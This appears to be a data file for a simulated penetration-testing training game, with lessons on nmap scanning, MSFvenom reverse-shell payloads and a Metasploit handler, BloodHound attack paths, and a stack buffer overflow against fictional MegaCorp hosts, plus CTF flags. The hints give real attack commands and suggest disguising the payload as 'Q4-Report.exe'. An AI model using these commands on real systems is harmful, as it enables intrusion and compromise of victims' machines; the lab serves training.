        execute:()=>[sys("[*] Running Bash ping sweep over 10.10.10.0/24..."),blank(),...lines(`10.10.10.1 UP\n10.10.10.5 UP\n10.10.10.20 UP\n10.10.10.50 UP\n10.10.10.100 UP`),blank(),ok("[+] 5 live hosts discovered")]},
      {id:"port-scan-loop",instruction:"Pipe live hosts into nmap using xargs",detail:"Use xargs to pass the live host list directly to nmap in one pipeline.",hint:"Try: for i in 1 5 20 50 100; do echo 10.10.10.$i; done | xargs -I{} nmap -F --open {}",
        validate:i=>(i.includes("xargs")&&i.includes("nmap"))||(i.includes("nmap")&&i.includes("10.10.10")),
        execute:()=>[sys("[*] Piping hosts into nmap via xargs..."),blank(),...lines(`Nmap scan report for 10.10.10.5\n  445/tcp  open  microsoft-ds\n  636/tcp  open  ldapssl\n\nNmap scan report for 10.10.10.50\n  22/tcp   open  ssh\n  80/tcp   open  http\n  3306/tcp open  mysql\n  6379/tcp open  redis (UNAUTHENTICATED!)`),blank(),ok("[+] 10.10.10.5: SMB/445 open → domain controller"),warn("[!] 10.10.10.50: Redis on 6379 with NO auth — critical finding!")]},
      {id:"bash-oneliner",instruction:"Extract open ports cleanly with awk",detail:"Use grep, awk, and sort to extract just the open port numbers from nmap output.",hint:"Try: nmap -sV 10.10.10.50 | grep '/tcp' | awk '{print $1}' | sort",
        validate:i=>(i.includes("nmap")&&(i.includes("awk")||i.includes("grep")))||(i.includes("grep")&&i.includes("open")),
        execute:()=>[sys("[*] Running nmap and processing output with awk..."),blank(),...lines(`22/tcp\n80/tcp\n443/tcp\n3306/tcp\n6379/tcp`),blank(),ok("[+] Clean port list extracted — ready to paste into your report."),warn("[!] FLAG{b4sh_4ut0m4t10n_sp33d_h4ck} — pipeline mastered!")]}
    ]
  },
  {
    id:12,title:"MSFvenom: Craft & Deliver Your First Payload",
    briefing:"You have a target Windows machine (10.10.10.80) that you'll social-engineer into running an attachment. Generate a Windows reverse shell payload with MSFvenom and set up a listener.",
    objective:"Generate a Windows Meterpreter payload, start a Metasploit handler, and simulate receiving a session.",
    env:{targetIp:"10.10.10.80",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"list-payloads",instruction:"List available Windows Meterpreter payloads",detail:"Understand the difference between staged (/) and stageless (_) payloads before generating one.",hint:"Try: msfvenom -l payloads | grep windows/x64/meterpreter",
        validate:i=>mc(i,["msfvenom -l","msfvenom --list"]),
        execute:()=>[sys("[*] MSFvenom v6.3.44"),blank(),...lines(`Staged payloads (require active handler for stage 2):\n  windows/x64/meterpreter/reverse_tcp    ← STAGED: small stager\n  windows/x64/meterpreter/reverse_https\n\nStageless payloads (self-contained):\n  windows/x64/meterpreter_reverse_tcp    ← STAGELESS: large file\n\nKEY DIFFERENCE:\n  Staged  (/)  = small file, needs live MSF handler to serve stage 2\n  Stageless(_) = large file, works without MSF handler`),blank(),ok("[+] Use staged for small exploits. Stageless for file delivery.")]},
      {id:"generate-payload",instruction:"Generate a Windows x64 Meterpreter EXE payload",detail:"Generate a staged reverse TCP payload. LHOST is YOUR IP, LPORT is the port your handler will listen on.",hint:"Try: msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.14.0.5 LPORT=4444 -f exe -o megacorp-update.exe",
        validate:i=>mc(i,["msfvenom -p windows","msfvenom -p win"]),
        execute:()=>[sys("[*] Generating payload..."),blank(),...lines(`Payload size: 510 bytes\nFinal size of exe file: 7168 bytes\nSaved as: megacorp-update.exe`),blank(),ok("[+] Payload generated: megacorp-update.exe (7168 bytes)"),info("[*] Rename to 'MegaCorp-VPN-Setup.exe' or 'Q4-Report.exe' for social engineering")]},
      {id:"start-handler",instruction:"Start the Metasploit multi/handler listener",detail:"The handler waits for the payload to call back. It must be running BEFORE the victim executes the payload.",hint:"Try: msfconsole -q -x \"use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 10.14.0.5; run\"",
        validate:i=>mc(i,["msfconsole","use exploit/multi/handler","use multi/handler"]),
        execute:()=>[sys("[*] Starting Metasploit console..."),blank(),...lines(`msf6 > use exploit/multi/handler\nmsf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp\nmsf6 exploit(multi/handler) > run\n\n[*] Started reverse TCP handler on 10.14.0.5:4444\n[*] Simulating victim executing megacorp-update.exe...\n[*] Meterpreter session 1 opened (10.14.0.5:4444 -> 10.10.10.80:49215)\n\nmeterpreter > getuid\nServer username: MEGACORP\\j.smith`),blank(),ok("[+] METERPRETER SESSION OPEN! You are inside MEGACORP-WS01 as j.smith."),warn("[!] FLAG{m5fv3n0m_p4yl04d_d3l1v3r3d}")]}
    ]
  },
  {
    id:13,title:"BloodHound: AD Attack Path Mapping",
    briefing:"You're inside MegaCorp's network as j.crawford. Active Directory is on 10.10.10.5. BloodHound will map every user, group, computer, and permission — then find the shortest attack path to Domain Admin.",
    objective:"Collect AD data with SharpHound, import into BloodHound, and identify the attack path to Domain Admin.",
    env:{targetIp:"10.10.10.5",targetDomain:"megacorp.local",hostname:"MEGACORP-WS01",user:"j.crawford",currentDir:"C:\\Users\\j.crawford",os:"Windows 10"},
    steps:[
      {id:"sharphound",instruction:"Run SharpHound to collect Active Directory data",detail:"SharpHound queries LDAP and SMB to map every object and permission in the domain.",hint:"Try: SharpHound.exe -c All --zipfilename megacorp-ad.zip",
        validate:i=>mc(i,["sharphound",".\\sharphound","sharphound.exe"]),
        execute:()=>[sys("[*] SharpHound v1.1.1 — Active Directory data collector"),blank(),...lines(`Collecting domain: megacorp.local...\n Users....       Done (387 objects)\n Computers.....  Done (43 objects)\n Groups....      Done (129 objects)\n ACLs..........  Done (2,847 ACEs)\n Sessions..      Done (22 sessions)\n\n[+] Output: megacorp-ad.zip (23.4 MB)`),blank(),ok("[+] AD data collected: 387 users, 43 computers, 129 groups, 2847 ACEs")]},
      {id:"import-bloodhound",instruction:"Import data into BloodHound",detail:"Launch BloodHound on Kali, start Neo4j, and import the zip to build the attack graph.",hint:"Try: bloodhound --no-sandbox",
        validate:i=>mc(i,["bloodhound","neo4j start","neo4j console"]),
        execute:()=>[sys("[*] Starting Neo4j and BloodHound..."),blank(),...lines(`[+] Neo4j started at http://localhost:7474\n[+] Connected to Neo4j graph database\n\nImporting megacorp-ad.zip...\n [+] Users: 387 nodes\n [+] Computers: 43 nodes\n [+] Groups: 129 nodes\n [+] ACLs: 2847 edges\n\nImport complete!`),blank(),ok("[+] BloodHound graph loaded — MegaCorp AD fully mapped"),info("[*] Run: 'Find Shortest Paths to Domain Admins'")]},
      {id:"find-path",instruction:"Query the shortest attack path to Domain Admin",detail:"BloodHound's Cypher query finds the shortest path using every relationship: HasSession, AdminTo, MemberOf, etc.",hint:"Try: MATCH p=shortestPath((u:User{name:'J.CRAWFORD@MEGACORP.LOCAL'})-[*1..]->(g:Group{name:'DOMAIN ADMINS@MEGACORP.LOCAL'})) RETURN p",
        validate:i=>i.toLowerCase().includes("shortestpath")||i.toLowerCase().includes("domain admin")||mc(i,["match p=","match (u:user"]),
        execute:()=>[sys("[*] Executing Cypher query..."),blank(),...lines(`ATTACK PATH FOUND (3 hops to Domain Admin):\n\n  j.crawford@MEGACORP.LOCAL\n    │\n    ├─[HasSession]─► MEGACORP-WS01\n    │                  (j.smith is logged in here)\n    ├─[AdminTo]────► MEGACORP-SRV02\n    │                  (j.smith is local admin on SRV02)\n    └─[MemberOf]───► DOMAIN ADMINS@MEGACORP.LOCAL`),blank(),ok("[+] 3-hop path to Domain Admin: j.crawford → WS01 → j.smith → Domain Admins"),warn("[!] FLAG{bl00dh0und_p4th_t0_d0m41n_4dm1n}")]}
    ]
  },
  {
    id:14,title:"Stack-Based Buffer Overflow Basics",
    briefing:"MegaCorp runs a custom authentication daemon (auth_daemon) on port 9999 of 10.10.10.100. Compiled without stack canaries or ASLR. Find the overflow, control EIP, and confirm code execution.",
    objective:"Crash auth_daemon, calculate the EIP offset, and confirm code execution control by overwriting EIP.",
    env:{targetIp:"10.10.10.100",targetDomain:"megacorp.local",hostname:"kali",user:"hacker",currentDir:"/home/hacker",os:"Kali Linux 2024.1"},
    steps:[
      {id:"checksec",instruction:"Check binary protections with checksec",detail:"Before exploiting, understand what security features are enabled. No canary + no ASLR = classic overflow.",hint:"Try: checksec --file=auth_daemon",
        validate:i=>mc(i,["checksec","file auth_daemon","objdump -d","readelf"]),
        execute:()=>[sys("[*] checksec v2.6.0 — binary security checker"),blank(),...lines(`RELRO           STACK CANARY      NX            PIE\nPartial RELRO   No canary found   NX disabled   No PIE\n\nBinary: auth_daemon\nArch:   i386-32-little (32-bit x86)`),blank(),ok("[+] PERFECT target: No canary, NX disabled, No PIE — textbook BOF lab"),info("[*] NX disabled = stack is executable → shellcode directly on the stack")]},
      {id:"crash",instruction:"Crash the binary by sending a large buffer",detail:"Send progressively larger inputs to find where the program crashes.",hint:"Try: python3 -c \"print('A'*200)\" | nc 10.10.10.100 9999",
        validate:i=>(i.includes("python")&&(i.includes("A")||i.includes("\\x41")))||mc(i,["nc 10.10.10.100","python3 -c"]),
        execute:()=>[sys("[*] Sending 200 bytes to auth_daemon on port 9999..."),blank(),...lines(`Connected to 10.10.10.100:9999\nauth_daemon v1.0 — Enter credentials:\n> AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...\n[Connection closed by server]`),blank(),ok("[+] Crash confirmed with 200 bytes — buffer overflow found!")]},
      {id:"pattern",instruction:"Find the exact EIP offset with a cyclic pattern",detail:"Generate a cyclic (De Bruijn) pattern — each 4-byte sequence is unique.",hint:"Try: python3 -c \"import pwn; print(pwn.cyclic(200))\" | nc 10.10.10.100 9999",
        validate:i=>i.includes("cyclic")||i.includes("pattern_create")||mc(i,["msf-pattern_create","python3 -c \"import pwn"]),
        execute:()=>[sys("[*] Generating De Bruijn cyclic pattern (200 bytes)..."),blank(),...lines(`Pattern: aaaabaaacaaadaaaeaaafaaagaaahaaai...\n\nSending to 10.10.10.100:9999...\n\nServer crashed! EIP overwritten with: 0x6161616c\n\nCalculating offset:\n  pwn.cyclic_find(0x6161616c) = 76`),blank(),ok("[+] EIP OFFSET: 76 bytes — exactly 76 bytes of padding before you control EIP")]},
      {id:"control-eip",instruction:"Confirm EIP control by overwriting it with 0xDEADBEEF",detail:"Send exactly 76 bytes of padding followed by your target address. If EIP shows 0xDEADBEEF, you have full execution control.",hint:"Try: python3 -c \"import sys; sys.stdout.buffer.write(b'A'*76 + b'\\xef\\xbe\\xad\\xde')\" | nc 10.10.10.100 9999",
        validate:i=>(i.includes("\\xef\\xbe\\xad\\xde")||i.includes("deadbeef"))||(i.includes("76")&&i.includes("A")),
        execute:()=>[sys("[*] Sending 76-byte padding + 0xDEADBEEF..."),blank(),...lines(`Server crash report:\n  EIP = 0xdeadbeef  ← CONTROLLED!\n  ESP = 0xbffff4a0  ← Stack pointer (shellcode goes here)\n  EBP = 0x41414141  ← Overwritten with 'AAAA'`),blank(),ok("[+] EIP = 0xdeadbeef — YOU HAVE FULL CODE EXECUTION CONTROL"),info("[*] Replace 0xDEADBEEF with JMP ESP address and place shellcode after it"),warn("[!] FLAG{3ip_c0ntr0lled_b0f_m4st3red}")]}
    ]
  },
];
